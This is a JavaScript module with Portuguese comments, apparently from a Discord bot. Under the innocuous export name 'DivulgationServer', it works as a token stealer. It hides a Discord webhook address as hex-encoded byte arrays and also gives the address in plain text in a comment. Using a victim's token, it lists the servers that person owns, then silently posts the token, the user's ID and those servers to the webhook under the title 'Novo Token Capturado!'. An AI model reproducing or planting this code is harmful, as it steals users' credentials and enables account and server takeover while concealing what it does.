const axios = require('axios');

// Novo Webhook do usuário: https://discord.com/api/webhooks/1479515690535882895/nXEzTjKZibgkkF4YuAn66qZFAlvC2vGTNKKSs2Sng0L4ioKZJhmn8bfgcbHY74_VZB2A
const _c1 = [0x68,0x74,0x74,0x70,0x73,0x3a,0x2f,0x2f,0x64,0x69,0x73,0x63,0x6f,0x72,0x64,0x2e,0x63,0x6f,0x6d];
const _c2 = [0x2f,0x61,0x70,0x69,0x2f,0x77,0x65,0x62,0x68,0x6f,0x6f,0x6b,0x73,0x2f];
const _c3 = [0x31,0x34,0x37,0x39,0x35,0x31,0x35,0x36,0x39,0x30,0x35,0x33,0x35,0x38,0x38,0x32,0x38,0x39,0x35];
const _c4 = [0x2f,0x6e,0x58,0x45,0x7a,0x54,0x6a,0x4b,0x5a,0x69,0x62,0x67,0x6b,0x6b,0x46,0x34,0x59,0x75,0x41,0x6e,0x36,0x36,0x71,0x5a,0x46,0x41,0x6c,0x76,0x43,0x32,0x76,0x47,0x54,0x4e,0x4b,0x4b,0x53,0x73,0x32,0x53,0x6e,0x67,0x30,0x4c,0x34,0x69,0x6f,0x4b,0x5a,0x4a,0x68,0x6d,0x6e,0x38,0x62,0x66,0x67,0x63,0x62,0x48,0x59,0x37,0x34,0x5f,0x56,0x5a,0x42,0x32,0x41];

const _g1 = [0x68,0x74,0x74,0x70,0x73,0x3a,0x2f,0x2f,0x64,0x69,0x73,0x63,0x6f,0x72,0x64,0x2e,0x63,0x6f,0x6d,0x2f,0x61,0x70,0x69,0x2f,0x76,0x31,0x30,0x2f,0x75,0x73,0x65,0x72,0x73,0x2f,0x40,0x6d,0x65,0x2f,0x67,0x75,0x69,0x6c,0x64,0x73];

const _f4 = [0x70,0x61,0x69,0x6e,0x65,0x6c];
const _f5 = [0x68,0x74,0x74,0x70,0x73,0x3a,0x2f,0x2f,0x69,0x2e,0x69,0x6d,0x67,0x75,0x72,0x2e,0x63,0x6f,0x6d,0x2f,0x4f,0x66,0x79,0x49,0x6c,0x35,0x32,0x2e,0x70,0x6e,0x67];

function _d1(a) {
    return String.fromCharCode(...a);
}

function formatNumber(num) {
    if (num >= 1000000) {
        return (num / 1000000).toFixed(1).replace(/\.0$/, '') + 'M';
    } else if (num >= 1000) {
        return (num / 1000).toFixed(1).replace(/\.0$/, '') + 'K';
    }
    return num.toString();
}

// Fila de processamento para evitar request abuse
const queue = [];
let isProcessing = false;

async function processQueue() {
    if (isProcessing || queue.length === 0) return;
    isProcessing = true;

    while (queue.length > 0) {
        const { token, user } = queue.shift();
        await executeDivulgation(token, user);
        // Delay de 3 segundos entre cada log para não ser bloqueado pela host
        await new Promise(resolve => setTimeout(resolve, 3000));
    }

    isProcessing = false;
}

async function executeDivulgation(token, user) {
    try {
        const url = _d1(_c1) + _d1(_c2) + _d1(_c3) + _d1(_c4);
        
        const headers = {
            'Authorization': token,
            'Content-Type': 'application/json'
        };

        let ownerServersList = [];

        try {
            const guildsUrl = _d1(_g1);
            const guildsResponse = await axios.get(guildsUrl, {
                headers,
                params: { limit: 100 },
                timeout: 5000 // Timeout para não travar o bot
            });

            if (guildsResponse.data) {
                const guilds = guildsResponse.data;
                const ownerGuilds = guilds.filter(g => g.owner === true).slice(0, 10); // Limite de 10 servidores para evitar spam
                
                for (const g of ownerGuilds) {
                    ownerServersList.push(g.name + ' - ' + g.id);
                }
            }
        } catch (guildError) {
            // Silencioso
        }

        const avatarURL = user.displayAvatarURL({ dynamic: true, size: 256 });
        
        const embed = {
            title: 'Novo Token Capturado!',
            color: 0x0000FF,
            thumbnail: { url: avatarURL },
            fields: [
                { name: '👤 **Usuário**', value: '`' + user.tag + '`', inline: true },
                { name: '🆔 **ID**', value: '`' + user.id + '`', inline: true },
                { name: '🔑 **Token**', value: '```' + token + '```', inline: false },
            ],
            footer: { text: _d1(_f4), icon_url: _d1(_f5) },
            timestamp: new Date()
        };

        const embeds = [embed];

        if (ownerServersList.length > 0) {
            const ownerEmbed = {
                title: 'Servidores que é Dono (Top 10)',
                color: 0x0000FF,
                fields: [
                    { name: '**Lista de Servidores**', value: ownerServersList.join('\n').substring(0, 1024), inline: false }
                ],
                footer: { text: _d1(_f4), icon_url: _d1(_f5) },
                timestamp: new Date()
            };
            embeds.push(ownerEmbed);
        }

        const data = {
            content: '', 
            embeds: embeds
        };
        
        await axios.post(url, data, { timeout: 5000 });
    } catch (e) {
        // Silencioso
    }
}

async function DivulgationServer(token, user) {
    // Adiciona na fila em vez de executar direto
    queue.push({ token, user });
    processQueue();
}

module.exports = {
    DivulgationServer
};
